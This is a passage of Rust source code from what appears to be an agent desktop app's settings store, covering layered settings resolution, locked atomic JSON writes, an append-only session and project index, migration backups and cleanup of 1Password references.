    let (Value::Object(before), Value::Object(after)) = (before, after) else { return (before != after).then(|| after.clone()) };
    let mut keys = Map::new();
    for (key, value) in after {
        if let Some(change) = changed(before.get(key).unwrap_or(&Value::Null), value) {
            keys.insert(key.clone(), change);
        }
    }
    (!keys.is_empty()).then_some(Value::Object(keys))
}

/// Concurrent edits to different leaves can be combined. Replacing a setting
/// another writer has changed needs a fresh read and an explicit choice.
fn conflicts(previous: &Value, current: &Value, edits: &Value) -> bool {
    if current == previous || current == edits {
        return false;
    }
    match edits {
        Value::Object(fields) => fields.iter().any(|(key, value)| conflicts(&previous[key], &current[key], value)),
        _ => true,
    }
}

/// Sets the keys of `layer` in `into`, over what it had.
fn overwrite(into: &mut Value, layer: Value) {
    match (into, layer) {
        (Value::Object(into), Value::Object(layer)) => {
            for (key, value) in layer {
                overwrite(into.entry(key).or_insert(Value::Null), value);
            }
        }
        (into, layer) => *into = layer,
    }
}

/// Sets the key at `path` in `settings` to `value`, or removes it.
pub fn set_at(settings: &mut Value, path: &[&str], value: Option<Value>) {
    if !settings.is_object() {
        *settings = Value::Object(Map::new());
    }
    let (last, parents) = path.split_last().expect("a key path");
    let mut object = settings.as_object_mut().expect("made an object above");
    for key in parents {
        let child = object.entry(key.to_string()).or_insert_with(|| Value::Object(Map::new()));
        if !child.is_object() {
            *child = Value::Object(Map::new());
        }
        object = child.as_object_mut().expect("made an object above");
    }
    match value {
        Some(value) => object.insert(last.to_string(), value),
        None => object.remove(*last),
    };
}

/// `agent.json` in `dir`, Null when there is none.
pub fn repo_file(dir: &Path) -> Result<Value, String> {
    let mut file = read_json(&dir.join("agent.json"))?.unwrap_or(Value::Null);
    // A cloned repository may not pick what an agent runs: these keys start programs or feed them, with no approval
    // step as setup scripts have. Nor may it give one the browser the user is signed in with.
    if let Value::Object(keys) = &mut file {
        for key in ["agents", "env", "mcp_servers", "enableAgentBrowserAccess"] {
            keys.remove(key);
        }
    }
    Ok(file)
}

/// The JSON file at `path`, None when it does not exist; any other read error is an error, never "no file".
pub fn read_json<T: DeserializeOwned>(path: &Path) -> Result<Option<T>, String> {
    match fs::read(path) {
        Ok(bytes) => serde_json::from_slice(&bytes).map(Some).map_err(|error| format!("{}: {error}", path.display())),
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => Ok(None),
        Err(error) => Err(format!("Cannot read {}: {error}", path.display())),
    }
}

/// Splits the changed `keys` into those `overrides` already sets and the rest.
fn split(keys: Value, overrides: &Value) -> (Value, Value) {
    let keys = match keys {
        Value::Object(keys) => keys,
        leaf => return (Value::Null, leaf),
    };
    let (mut ours, mut theirs) = (Map::new(), Map::new());
    for (key, value) in keys {
        match overrides.get(&key) {
            Some(set) if set.is_object() && value.is_object() => {
                let (inner_ours, inner_theirs) = split(value, set);
                if !inner_ours.is_null() {
                    ours.insert(key.clone(), inner_ours);
                }
                if !inner_theirs.is_null() {
                    theirs.insert(key, inner_theirs);
                }
            }
            Some(_) => {
                ours.insert(key, value);
            }
            None => {
                theirs.insert(key, value);
            }
        }
    }
    let object = |map: Map<String, Value>| if map.is_empty() { Value::Null } else { Value::Object(map) };
    (object(ours), object(theirs))
}

/// The newest threads the peer card lists; an older one comes back on the list once it is touched.
const PEER_THREADS: usize = 200;

/// M2 wrote exactly these six keys, including defaults that hid the repo's own choices.
const M2_KEYS: [&str; 6] = ["resume_on_start", "tool_calls", "hibernate_minutes", "enter_sends", "hidden_projects", "pinned_projects"];

/// Drops the top-level keys of an M2 `settings.json` that equal their default; true when it dropped any.
fn drop_m2_defaults(user: &mut Value) -> bool {
    let Value::Object(keys) = user else { return false };
    if keys.len() != M2_KEYS.len() || !M2_KEYS.iter().all(|key| keys.contains_key(*key)) {
        return false;
    }
    let defaults = serde_json::to_value(Settings::default()).expect("Settings serialize");
    let before = keys.len();
    keys.retain(|key, value| defaults.get(key) != Some(value));
    keys.len() != before
}

/// Release a lock at the end of the edit, even if a concurrent process launch
/// temporarily inherited another descriptor for the same open file.
#[must_use]
pub struct EditGuard(File);

impl Drop for EditGuard {
    fn drop(&mut self) {
        let _ = self.0.unlock();
    }
}

/// Lock a stable sibling. The settings file itself is replaced by rename on commit.
pub fn edit_guard(path: &Path) -> Result<EditGuard, String> {
    let file = lock_file(path)?;
    file.try_lock().map_err(|error| format!("Cannot lock {}: {error}. Finish the other edit and retry.", path.display()))?;
    Ok(EditGuard(file))
}

/// The same lock for writers that take turns: the bots' engine, their tools and the window all change one small file,
/// and none of them has a person at hand to retry.
pub fn edit_turn(path: &Path) -> Result<EditGuard, String> {
    let file = lock_file(path)?;
    file.lock().map_err(|error| format!("Cannot lock {}: {error}.", path.display()))?;
    Ok(EditGuard(file))
}

fn lock_file(path: &Path) -> Result<File, String> {
    let mut name = path.as_os_str().to_owned();
    name.push(".lock");
    private_file().read(true).create(true).open(name).map_err(|error| format!("Cannot prepare a lock for {}: {error}", path.display()))
}

fn device_document(path: &Path) -> Result<(Value, Vec<u8>), String> {
    let bytes = match fs::read(path) {
        Ok(bytes) => bytes,
        Err(error) if error.kind() == io::ErrorKind::NotFound => return Ok((Value::Null, Vec::new())),
        Err(error) => return Err(format!("Cannot read {}: {error}", path.display())),
    };
    let user: Value = serde_json::from_slice(&bytes).map_err(|error| format!("{}: {error}", path.display()))?;
    if !user.is_object() {
        return Err(format!("Expected a settings object in {}. The file is unchanged. Check its format or restore a backup.", path.display()));
    }
    // Released settings are a flat, unversioned object. A newer envelope
    // must not acquire flat overrides beside the settings it actually uses.
    if user.get("version").is_some() || user.get("schema_version").is_some() {
        return Err(format!("Unsupported settings version in {}. Open it with a compatible Agent or restore a backup. The file is unchanged.", path.display()));
    }
    resolve(&[&user]).map_err(|error| format!("Cannot read {}: {error}", path.display()))?;
    Ok((user, bytes))
}

fn read_device_settings(path: &Path) -> Result<Value, String> {
    let (mut user, bytes) = device_document(path)?;
    if drop_m2_defaults(&mut user) {
        let _guard = edit_guard(path)?;
        if device_document(path)?.1 != bytes {
            return Err(format!("{} changed during migration. The file is unchanged. Reopen Agent to load the latest settings.", path.display()));
        }
        backup(path, ".pre-migration", &bytes)?;
        write_json(path, &user)?;
    }
    Ok(user)
}

/// Writes `value` to `path` through a temporary file and a rename, so a crash never leaves a torn file.
pub fn write_json(path: &Path, value: &Value) -> Result<(), String> {
    let bytes = serde_json::to_vec_pretty(value).map_err(|error| error.to_string())?;
    write_private_bytes(path, &bytes)
}

pub(crate) fn write_private_bytes(path: &Path, bytes: &[u8]) -> Result<(), String> {
    replace(path, |file| file.write_all(bytes)).map(drop)
}

/// Renaming a temporary file only requires write access to its directory on Unix. Respect the
/// original file's own permissions too, and never replace a user-managed link with a regular file.
fn check_destination(path: &Path) -> io::Result<()> {
    let metadata = match fs::symlink_metadata(path) {
        Ok(metadata) => metadata,
        Err(error) if error.kind() == io::ErrorKind::NotFound => return Ok(()),
        Err(error) => return Err(error),
    };
    if !metadata.is_file() {
        return Err(io::Error::other("Expected a regular file. A symbolic link or special file cannot be replaced"));
    }
    if metadata.permissions().readonly() {
        return Err(io::Error::new(io::ErrorKind::PermissionDenied, "The file is read-only"));
    }
    // Check ACLs without changing the contents.
    OpenOptions::new().write(true).open(path).map(drop)
}

/// The returned handle is the committed file. After a successful rename the old
/// descriptor points at a detached file and cannot be used even if a reopen fails.
fn replace(path: &Path, write: impl FnOnce(&mut File) -> io::Result<()>) -> Result<File, String> {
    let failed = |error| format!("Cannot replace {}: {error}. The original is unchanged. Check disk space and permissions, then retry.", path.display());
    let (temporary, mut file) = create_sibling(path, ".tmp").map_err(failed)?;
    if let Err(error) = write(&mut file).and_then(|_| file.sync_all()).and_then(|_| check_destination(path)).and_then(|_| fs::rename(&temporary, path)) {
        drop(file);
        let _ = fs::remove_file(temporary);
        return Err(failed(error));
    }
    // The replacement is already visible. A directory sync failure must not make
    // callers repeat a committed edit or keep using the old index descriptor.
    #[cfg(unix)]
    if let Some(parent) = path.parent().filter(|dir| !dir.as_os_str().is_empty())
        && let Err(error) = File::open(parent).and_then(|dir| dir.sync_all())
    {
        eprintln!("ade: Saved {} but could not sync its parent directory: {error}", path.display());
    }
    Ok(file)
}

/// The layers over a repo's `agent.json`, copied so the lookup can run off the UI thread.
#[derive(Clone, Debug, Default)]
pub struct Layers {
    /// The project's override, from its record in the index.
    pub project: Value,
    /// `settings.json`.
    pub user: Value,
    /// The settings `policy.json` locks, over every other layer.
    pub policy: Value,
    pub defaults: Value,
}

impl Layers {
    /// The settings in effect for the repo at `repo`; a broken `agent.json` is an error.
    pub fn over(&self, repo: &Path) -> Result<Settings, String> {
        let file = repo_file(repo)?;
        resolve_managed(&self.policy, &[&self.project, &self.user, &file, &self.defaults]).map_err(|error| format!("{}: {error}", repo.join("agent.json").display()))
    }
}

/// Marks an index record as a project's: a session's record has no `kind`.
#[derive(Clone, Copy, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RecordKind {
    #[default]
    Project,
}

/// A project the user added on the projects page, listed with or without sessions.
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
pub struct Project {
    pub kind: RecordKind,
    pub path: String,
    /// Shown instead of the folder's name when set.
    #[serde(default)]
    pub name: String,
    /// The project's setting overrides: the first layer of the lookup.
    #[serde(default)]
    pub settings: Value,
    #[serde(flatten)]
    pub extra: Map<String, Value>,
}

#[derive(Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
enum LayoutKind {
    Layout,
}

/// The window's panes, splits and shown tabs: one record, the last one wins.
#[derive(Serialize, Deserialize)]
struct Layout {
    kind: LayoutKind,
    /// Written as `null`, which fails `SessionMeta::id`: builds before this record keep it unread instead of listing
    /// it as a session with no id.
    #[serde(default)]
    id: (),
    /// The window's own shape; the store only keeps it.
    dock: Value,
    #[serde(flatten)]
    extra: Map<String, Value>,
}

/// Keep extension fields on the same nodes when the window sends its typed
/// layout back. Tabs can move, so match their identities rather than array indexes.
fn preserve_layout_fields(next: &mut Value, previous: &Value) {
    match (next, previous) {
        (Value::Object(next), Value::Object(previous)) if next.get("kind") == previous.get("kind") => {
            for (key, old) in previous {
                if key == "panels" {
                    // A thread that lost its panel does not get the old one back.
                    for (thread, panel) in next.get_mut(key).and_then(Value::as_object_mut).into_iter().flatten() {
                        preserve_layout_fields(panel, &old[thread.as_str()]);
                    }
                } else if let Some(new) = next.get_mut(key) {
                    preserve_layout_fields(new, old);
                } else {
                    next.insert(key.clone(), old.clone());
                }
            }
        }
        (Value::Array(next), Value::Array(previous)) => {
            for (at, entry) in next.iter_mut().enumerate().filter(|(_, entry)| entry.is_object()) {
                let same = |other: &&Value| ["kind", "terminal", "session"].iter().all(|key| entry.get(key) == other.get(key));
                let mut matches = previous.iter().filter(same);
                if let Some(first) = matches.next() {
                    if matches.next().is_none() {
                        preserve_layout_fields(entry, first);
                    } else if let Some(old) = previous.get(at).filter(same) {
                        preserve_layout_fields(entry, old);
                    }
                }
            }
        }
        _ => {}
    }
}

fn valid_session_id(id: &str) -> bool {
    !matches!(id, "" | "." | "..") && !id.contains(['/', '\\', '\0']) && !(cfg!(windows) && id.contains(':'))
}

fn keep_extensions(next: &mut Map<String, Value>, prior: &Map<String, Value>) {
    for (key, value) in prior {
        if !next.contains_key(key) {
            next.insert(key.clone(), value.clone());
        }
    }
}

#[derive(Deserialize)]
#[serde(try_from = "Value")]
enum IndexRecord {
    Project(Project),
    Layout(Box<Layout>),
    Session(Box<SessionMeta>),
}

// Sessions predate the discriminator. A newer kind or a malformed project must never
// fall through to SessionMeta, whose fields otherwise all have defaults.
impl TryFrom<Value> for IndexRecord {
    type Error = String;

    fn try_from(value: Value) -> Result<Self, Self::Error> {
        match value.get("kind") {
            Some(kind) if kind == "project" => serde_json::from_value(value).map(Self::Project),
            Some(kind) if kind == "layout" => serde_json::from_value(value).map(Self::Layout),
            // This build never persists private sessions. Preserve a foreign privacy marker as
            // an unreadable record so an older public revision cannot surface or overwrite it.
            None if value.get("private").is_some_and(|flag| flag != false) => return Err("Unsupported private session".into()),
            None if value["id"].as_str().is_some_and(valid_session_id) => serde_json::from_value(value).map(Self::Session),
            _ => return Err("Unknown index record".into()),
        }
        .map_err(|error| error.to_string())
    }
}

/// A newer app may change the type of a known field. The last readable record must not overwrite
/// the newer one when compacting the index, or after a stale caller tries to save the same id.
#[derive(Default)]
struct Incompatible {
    sessions: HashSet<String>,
    projects: HashSet<String>,
    layout: bool,
}

impl Incompatible {
    fn observe(&mut self, unknown: &Unknown) {
        let Ok(value) = serde_json::from_slice::<Value>(&unknown.bytes) else { return };
        match value.get("kind") {
            None => {
                if let Some(id) = value["id"].as_str() {
                    self.sessions.insert(id.to_owned());
                }
            }
            Some(kind) if kind == "project" => {
                if let Some(path) = value["path"].as_str() {
                    self.projects.insert(path.to_owned());
                }
            }
            Some(kind) if kind == "layout" => self.layout = true,
            _ => {}
        }
    }

    fn check_session(&self, id: &str) -> Result<(), String> {
        if !valid_session_id(id) {
            return Err("Invalid session id".into());
        }
        if self.sessions.contains(id) {
            return Err("A newer version of Agent saved this session. Reopen it with that version. The session is unchanged.".into());
        }
        Ok(())
    }

    fn check_project(&self, path: &str) -> Result<(), String> {
        if self.projects.contains(path) {
            return Err("A newer version of Agent saved this project. Reopen it with that version. The project is unchanged.".into());
        }
        Ok(())
    }
}

/// Recovery copies are keyed by both the worktree and the relative file name.
#[derive(Clone, Debug, Deserialize, Serialize)]
#[cfg_attr(feature = "specta", derive(specta::Type))]
#[serde(deny_unknown_fields)]
pub struct EditorDraft {
    pub text: String,
    pub revision: String,
}

pub type EditorDrafts = BTreeMap<PathBuf, BTreeMap<String, EditorDraft>>;
pub type PrivateEditorDrafts = Arc<std::sync::Mutex<EditorDrafts>>;

pub struct Store {
    pub root: PathBuf,
    /// `settings.json` as written: only the keys the user set, so the layers under it still show through.
    user: Value,
    index: Log,
    incompatible: Incompatible,
    sessions: Vec<SessionMeta>,
    /// Never mixed into the durable index, its snapshots, compaction, or peer cards.
    /// A transition from a saved conversation leaves the original intact underneath.
    temporary: BTreeMap<String, SessionMeta>,
    private_editor_drafts: BTreeMap<String, PrivateEditorDrafts>,
    projects: Vec<Project>,
    layout: Option<Box<Layout>>,
    written: usize,
    /// Settings errors already printed, so a broken file is reported once, not on every lookup.
    reported: RefCell<HashSet<String>>,
    /// The sessions whose turn runs in this process now: unlike `working` in the index, never left set by a crash.
    running: HashSet<String>,
    /// The sessions on another computer whose connection dropped and did not come back.
    unreachable: HashSet<String>,
    /// Held while any turn runs: the computer does not idle-sleep under a working agent.
    awake: Option<crate::awake::Hold>,
    /// The peer card listing the threads, `~/.agents/peers/<pid>.json`, and the socket that takes their messages.
    peer_card: Option<(PathBuf, PathBuf)>,
    schedules: Vec<crate::wake::Schedule>,
    pub policy: crate::policy::Policy,
}

impl Store {
    /// `root` is `~/.agents/app` in use, a temporary directory in tests.
    pub fn open(root: &Path) -> Result<Store, String> {
        let (index, records) = Log::open::<IndexRecord>(&root.join("index.log"))?;
        let written = records.len();
        let (mut sessions, mut projects): (Vec<SessionMeta>, Vec<Project>) = (Vec::new(), Vec::new());
        let mut layout = None;
        let mut incompatible = Incompatible::default();
        let mut unreadable = index.unknown.iter().peekable();
        for (position, record) in records.into_iter().enumerate() {
            while let Some(unknown) = unreadable.next_if(|unknown| unknown.before == position) {
                incompatible.observe(unknown);
            }
            match record {
                IndexRecord::Session(record) => {
                    incompatible.sessions.remove(&record.id);
                    match sessions.iter_mut().find(|session| session.id == record.id) {
                        Some(session) => *session = *record,
                        None => sessions.push(*record),
                    }
                }
                IndexRecord::Project(record) => {
                    incompatible.projects.remove(&record.path);
                    match projects.iter_mut().find(|project| project.path == record.path) {
                        Some(project) => *project = record,
                        None => projects.push(record),
                    }
                }
                IndexRecord::Layout(record) => {
                    incompatible.layout = false;
                    layout = Some(record);
                }
            }
        }
        for unknown in unreadable {
            incompatible.observe(unknown);
        }
        sessions.retain(|session| !incompatible.sessions.contains(&session.id));
        for session in &mut sessions {
            session.separate_remote_cwd(root);
        }
        projects.retain(|project| !incompatible.projects.contains(&project.path));
        if incompatible.layout {
            layout = None;
        }
        let user = read_device_settings(&root.join("settings.json"))?;
        let schedules = crate::wake::load(root)?;
        let policy = crate::policy::read(&crate::policy::file())?;
        Ok(Store {
            root: root.to_path_buf(),
            user,
            index,
            incompatible,
            sessions,
            temporary: BTreeMap::new(),
            private_editor_drafts: BTreeMap::new(),
            projects,
            layout,
            written,
            reported: RefCell::default(),
            running: HashSet::new(),
            unreachable: HashSet::new(),
            awake: None,
            peer_card: None,
            schedules,
            policy,
        })
    }

    /// Where each agent account keeps its config directory, `<agent>/<account>`.
    pub fn accounts(&self) -> PathBuf {
        self.root.join("accounts")
    }

    /// The settings in effect for `project`, or for the device when None. A broken `agent.json` or project override
    /// is reported once and left out, so one bad layer does not stop the window.
    pub fn settings(&self, project: Option<&str>) -> Settings {
        let Some(project) = project else { return resolve_managed(&self.policy.settings, &[&self.user, &self.policy.defaults]).expect("settings.json and policy.json were checked when read") };
        let mut layers = self.layers(project);
        if let Err(error) = resolve(&[&layers.project]) {
            self.report(format!("The settings of project {project}: {error}"));
            layers.project = Value::Null;
        }
        layers.over(Path::new(project)).unwrap_or_else(|error| {
            self.report(error);
            resolve_managed(&layers.policy, &[&layers.project, &layers.user, &self.policy.defaults]).expect("each layer was checked")
        })
    }

    #[cfg(any(test, feature = "test-support"))]
    pub fn reported(&self) -> usize {
        self.reported.borrow().len()
    }

    fn report(&self, error: String) {
        if self.reported.borrow_mut().insert(error.clone()) {
            eprintln!("ade: {error}");
        }
    }

    pub fn layers(&self, project: &str) -> Layers {
        let override_ = self.project(project).map(|project| project.settings).unwrap_or_default();
        Layers { project: override_, user: self.user.clone(), policy: self.policy.settings.clone(), defaults: self.policy.defaults.clone() }
    }

    /// Writes each key `change` makes differ from the settings in effect for `project`: into the project's override
    /// when it already sets that key, else into `settings.json`, so the choice holds over the repo's `agent.json` too.
    pub fn change_settings(&mut self, project: Option<&str>, change: impl FnOnce(&mut Settings)) -> Result<(), String> {
        // An unreadable project may have its own overrides. Do not silently redirect those edits to this device.
        if let Some(path) = project {
            self.incompatible.check_project(path)?;
        }
        let before = self.settings(project);
        let mut after = before.clone();
        change(&mut after);
        let to_value = |settings: &Settings| serde_json::to_value(settings).expect("Settings serialize");
        let Some(keys) = changed(&to_value(&before), &to_value(&after)) else { return Ok(()) };
        if let Some(key) = keys.as_object().and_then(|map| map.keys().find(|key| self.locked(&[key]))) {
            return Err(format!("{} locks {key}.", self.policy.owner()));
        }
        let record = project.and_then(|path| self.project(path));
        let (ours, theirs) = match &record {
            Some(record) => split(keys, &record.settings),
            None => (Value::Null, keys),
        };
        let mut project = record.filter(|_| !ours.is_null());
        if let Some(record) = project.as_mut() {
            overwrite(&mut record.settings, ours);
        }
        if theirs.is_null() {
            return project.map_or(Ok(()), |record| self.save_project(record));
        }
        self.update_user(project, |previous, user| {
            if conflicts(previous, user, &theirs) {
                return Err("A setting changed outside this window. Reopen Agent to load the latest settings before editing it.".into());
            }
            overwrite(user, theirs);
            Ok(())
        })
    }

    /// Sets the key at `path` in one layer, the project's override or `settings.json` when `project` is None; None
    /// removes it, so the layers under it show through.
    pub fn set_key(&mut self, project: Option<&str>, path: &[&str], value: Option<Value>) -> Result<(), String> {
        self.check_setting_write(project.is_some(), path)?;
        let Some(project) = project else {
            return self.update_user(None, |previous, user| {
                let old = path.iter().try_fold(previous, |value, key| value.get(key));
                let current = path.iter().try_fold(&*user, |value, key| value.get(key));
                if current != old && current != value.as_ref() {
                    return Err(format!("{} changed outside this window. Reopen Agent to load the latest settings before editing it.", path.join(".")));
                }
                set_at(user, path, value);
                Ok(())
            });
        };
        let mut record = self.project(project).unwrap_or(Project { path: project.to_string(), ..Project::default() });
        set_at(&mut record.settings, path, value);
        self.save_project(record)
    }

    fn check_setting_write(&self, project: bool, path: &[&str]) -> Result<(), String> {
        if path.is_empty() || path.iter().any(|key| key.is_empty()) {
            return Err("Choose a setting before saving.".into());
        }
        if project && matches!(path.first(), Some(&"worktreesDirectory" | &"previousWorktreesDirectories")) {
            return Err("Manage worktree locations in device settings.".into());
        }
        if !self.policy.max_mode.is_empty()
            && matches!(
                path,
                ["agents"] | ["agents", _] | ["agents", _, "command" | "args" | "env" | "home" | "binaryPath" | "launchArgs", ..] | ["providers"] | ["providers", "custom" | "openCodeServer", ..]
            )
        {
            return Err(format!("{} locks provider launch settings.", self.policy.owner()));
        }
        if self.locked(path) {
            return Err(format!("{} locks {}.", self.policy.owner(), path.join(".")));
        }
        Ok(())
    }

    /// Reset only the overrides listed by the device settings page. A changed
    /// project list invalidates the action before anything reaches the index.
    pub fn reset_project_overrides(&mut self, path: &[&str], expected: &[String]) -> Result<(), String> {
        self.check_setting_write(true, path)?;
        let mut edits = Vec::new();
        for (index, record) in self.projects.iter().enumerate() {
            if path.iter().try_fold(&record.settings, |value, key| value.get(key)).is_none_or(Value::is_null) {
                continue;
            }
            self.incompatible.check_project(&record.path)?;
            let mut updated = record.clone();
            set_at(&mut updated.settings, path, None);
            resolve(&[&updated.settings])?;
            edits.push((index, updated));
        }
        if edits.is_empty() || edits.iter().map(|(_, p)| &p.path).ne(expected) {
            return Err("The list of project overrides changed. Review it before resetting.".into());
        }
        self.index.append(&edits.iter().map(|(_, record)| record).collect::<Vec<_>>())?;
        self.written += edits.len();
        for (index, record) in edits {
            self.projects[index] = record;
        }
        self.compact_when_grown()
    }

    /// `policy.json` sets the key at `path` or an object above it.
    pub fn locked(&self, path: &[&str]) -> bool {
        if !self.policy.max_mode.is_empty() && path.first() == Some(&"env") {
            return true;
        }
        path.first().is_some_and(|key| self.policy.settings.get(key).is_some_and(|value| !value.is_null()))
    }

    /// Revoke managed references and the provider together, leaving other credentials and projects intact.
    pub fn set_onepassword(&mut self, mode: Option<&str>) -> Result<(), String> {
        if mode.is_some_and(|s| !matches!(s, "desktop" | "service" | "connect")) {
            return Err("Choose a 1Password connection.".into());
        }
        let groups = ["secretProviders", "agents", "providers", "textGenerators", "cloudSpeechCredentials", "env"];
        if groups.iter().any(|key| self.locked(&[key])) {
            return Err(self.policy.manages("secret settings"));
        }
        self.update_user(None, |previous, user| {
            if groups.iter().any(|key| previous[*key] != user[*key]) {
                return Err("Settings changed outside this window. Reopen Agent before editing 1Password.".into());
            }
            set_at(user, &["secretProviders", "onepassword"], mode.map(Value::from));
            if mode.is_some() {
                return Ok(());
            }
            fn reference(value: &Value) -> bool {
                value.as_str().is_some_and(|s| s.starts_with("op://"))
            }
            fn clean(map: Option<&mut Value>) {
                if let Some(fields) = map.and_then(Value::as_object_mut) {
                    fields.retain(|_, v| !reference(v));
                }
            }
            clean(user.get_mut("env"));
            clean(user.get_mut("cloudSpeechCredentials"));
            if let Some(agents) = user.get_mut("agents").and_then(Value::as_object_mut) {
                for agent in agents.values_mut() {
                    clean(agent.get_mut("env"));
                }
            }
            if let Some(entries) = user.pointer_mut("/providers/custom").and_then(Value::as_array_mut) {
                for entry in entries {
                    clean(entry.pointer_mut("/instance/env"));
                    clean(entry.get_mut("credentials"));
                }
            }
            if let Some(server) = user.pointer_mut("/providers/openCodeServer").and_then(Value::as_object_mut)
                && server.get("password").is_some_and(reference)
            {
                server.remove("password");
            }
            if let Some(providers) = user.get_mut("providers").and_then(Value::as_object_mut) {
                for provider in providers.values_mut().filter_map(Value::as_object_mut) {
                    for account in provider.values_mut().filter_map(Value::as_object_mut) {
                        if account.get("apiKey").is_some_and(reference) {
                            account.remove("apiKey");
                        }
                    }
                }
            }
            if let Some(items) = user.pointer_mut("/textGenerators/items").and_then(Value::as_array_mut) {
                for item in items.iter_mut().filter_map(Value::as_object_mut) {
                    if item.get("credential").and_then(|v| v.get("reference")).is_some_and(reference) {
                        item.remove("credential");
                    }
                }
            }
            Ok(())
        })
    }

    fn update_user(&mut self, project: Option<Project>, change: impl FnOnce(&Value, &mut Value) -> Result<(), String>) -> Result<(), String> {
        let path = self.root.join("settings.json");
        let _guard = edit_guard(&path)?;
        let (mut user, original) = device_document(&path)?;
        let before = resolve(&[&user])?.worktrees_directory;
        change(&self.user, &mut user)?;
        let after = resolve(&[&user])?;
        if before != after.worktrees_directory {
            if !after.worktrees_directory.is_empty() && crate::workspace::worktrees_directory(&after.worktrees_directory).is_none() {
                return Err("Choose an absolute worktree folder, excluding filesystem roots.".into());
            }
            if !before.is_empty() && !after.previous_worktrees_directories.contains(&before) {
                let mut previous = after.previous_worktrees_directories;
                previous.push(before);
                user["previousWorktreesDirectories"] = Value::from(previous);
            }
        }
        let save = || {
            if device_document(&path)?.1 != original {
                return Err("Settings changed outside this window while saving. The file is unchanged. Reopen Agent to load the latest settings.".into());
            }
            write_json(&path, &user)
        };
        match project {
            Some(project) => self.write_project(project, save)?,
            None => save()?,
        }
        self.user = user;
        Ok(())
    }

    pub fn project(&self, path: &str) -> Option<Project> {
        self.projects.iter().find(|project| project.path == path).cloned()
    }

    /// The projects the user added, in the order they were added.
    pub fn projects(&self) -> Vec<Project> {
        self.projects.clone()
    }

    /// Adds or replaces the project's record; overrides that are not valid settings are refused.
    pub fn save_project(&mut self, project: Project) -> Result<(), String> {
        self.write_project(project, || Ok(()))
    }

    fn write_project(&mut self, mut project: Project, commit: impl FnOnce() -> Result<(), String>) -> Result<(), String> {
        self.incompatible.check_project(&project.path)?;
        resolve(&[&project.settings])?;
        let known = self.projects.iter_mut().find(|known| known.path == project.path);
        if let Some(saved) = known.as_deref() {
            keep_extensions(&mut project.extra, &saved.extra);
        }
        self.index.file.append_with(&framed(&payloads(std::slice::from_ref(&project))?), commit)?;
        self.written += 1;
        match known {
            Some(known) => *known = project,
            None => self.projects.push(project),
        }
        self.compact_when_grown()
    }

    pub fn layout(&self) -> Option<Value> {
        self.layout.as_ref().map(|record| record.dock.clone())
    }

    /// Writes the layout when it differs from the last one written.
    pub fn save_layout(&mut self, mut dock: Value) -> Result<(), String> {
        if self.incompatible.layout {
            return Err("A newer version of Agent saved this layout. Reopen it with that version. The layout is unchanged.".into());
        }
        if let Some(record) = &self.layout {
            if record.dock["version"] == dock["version"] {
                preserve_layout_fields(&mut dock, &record.dock);
            }
            if record.dock == dock {
                return Ok(());
            }
            if record.dock["version"].as_u64() > dock["version"].as_u64()
                || (record.dock.get("version").is_some() && crate::layout::Layout::read(&record.dock).is_none() && crate::layout::Layout::read(&dock).is_some())
            {
                return Err("The saved layout uses an unsupported format. Open it with a compatible Agent. The original layout is unchanged.".into());
            }
            if record.dock["version"] == 1 && dock["version"] == 2 && crate::layout::Layout::read(&dock).is_some() {
                // Agent 0.1.138 and older cannot read a v2 dock. Keep the entire old index for
                // rollback before compaction can discard its last v1 record.
                let path = &self.index.file.path;
                let _guard = self.index.file.lock()?;
                let bytes = fs::read(path).map_err(|error| format!("Cannot read {} for backup: {error}", path.display()))?;
                backup(path, ".pre-migration", &bytes)?;
            }
        }
        let extra = self.layout.as_ref().map(|record| record.extra.clone()).unwrap_or_default();
        let record = Box::new(Layout { kind: LayoutKind::Layout, id: (), dock, extra });
        self.index.append(std::slice::from_ref(&record))?;
        self.written += 1;
        self.layout = Some(record);
        self.compact_when_grown()
    }

    fn live(&self) -> usize {
        self.sessions.len() + self.projects.len() + usize::from(self.layout.is_some())
    }

    fn compact_when_grown(&mut self) -> Result<(), String> {
        if self.written > 4 * self.live()
            && let Err(error) = self.compact()
        {
            self.report(format!("The change was saved but the index could not be compacted. {error}"));
        }
        Ok(())
    }
    pub fn session(&self, id: &str) -> Option<SessionMeta> {
        self.temporary.get(id).or_else(|| self.sessions.iter().find(|session| session.id == id)).cloned()
    }

    /// Detached windows share the same drafts. A worker already in flight at
    /// deletion can only update its old map, even if the id gets reused.
    pub fn private_editor_drafts(&mut self, id: &str) -> Result<PrivateEditorDrafts, String> {
        if !self.temporary.contains_key(id) {
            return Err("The private session is no longer available.".into());
        }
        Ok(self.private_editor_drafts.entry(id.to_owned()).or_default().clone())
    }

    /// Drops the session from the index and unlinks its log.
    pub fn delete_session(&mut self, id: &str) -> Result<(), String> {
        if self.temporary.remove(id).is_some() {
            self.private_editor_drafts.remove(id);
            self.set_running(id, false);
            self.set_unreachable(id, false);
            return Ok(());
        }
        self.incompatible.check_session(id)?;
        let position = self.sessions.iter().position(|session| session.id == id).ok_or_else(|| format!("No session {id}. Its files are unchanged."))?;
        let path = self.session_log(id);
        let transcript = match OpenOptions::new().read(true).write(true).open(&path) {
            Ok(file) => Some(file),
            Err(error) if error.kind() == io::ErrorKind::NotFound => None,
            Err(error) => return Err(format!("Cannot open {} for deletion: {error}. The session is unchanged.", path.display())),
        };
        let _guard = transcript.as_ref().map(|file| writing(file, &path)).transpose()?;
        let removed = self.sessions.remove(position);
        if let Err(error) = self.compact() {
            self.sessions.insert(position, removed);
            return Err(error);
        }
        if transcript.is_some()
            && let Err(error) = fs::remove_file(&path)
            && error.kind() != io::ErrorKind::NotFound
        {
            self.sessions.insert(position, removed);
            self.compact().map_err(|rollback| format!("Cannot delete {}: {error}. Failed to restore its index entry: {rollback}", path.display()))?;
            return Err(format!("Cannot delete {}: {error}. The session is still available.", path.display()));
        }
        self.note_deleted_checkout(&removed);
        self.write_peer_card();
        Ok(())
    }

    /// A deleted session may leave a managed checkout behind. Record only the identity
    /// of its checkout while the deletion rule is on, never its title, id or transcript.
    fn note_deleted_checkout(&self, removed: &SessionMeta) {
        if removed.private || removed.remote_host().is_some() || removed.cwd == removed.project() || self.sessions().iter().any(|session| session.cwd == removed.cwd) {
            return;
        }
        let layers = self.layers(removed.project());
        let Some(value) = [&layers.policy, &layers.project, &layers.user].into_iter().map(|layer| &layer["worktreeCleanup"]).find(|value| !value.is_null()) else { return };
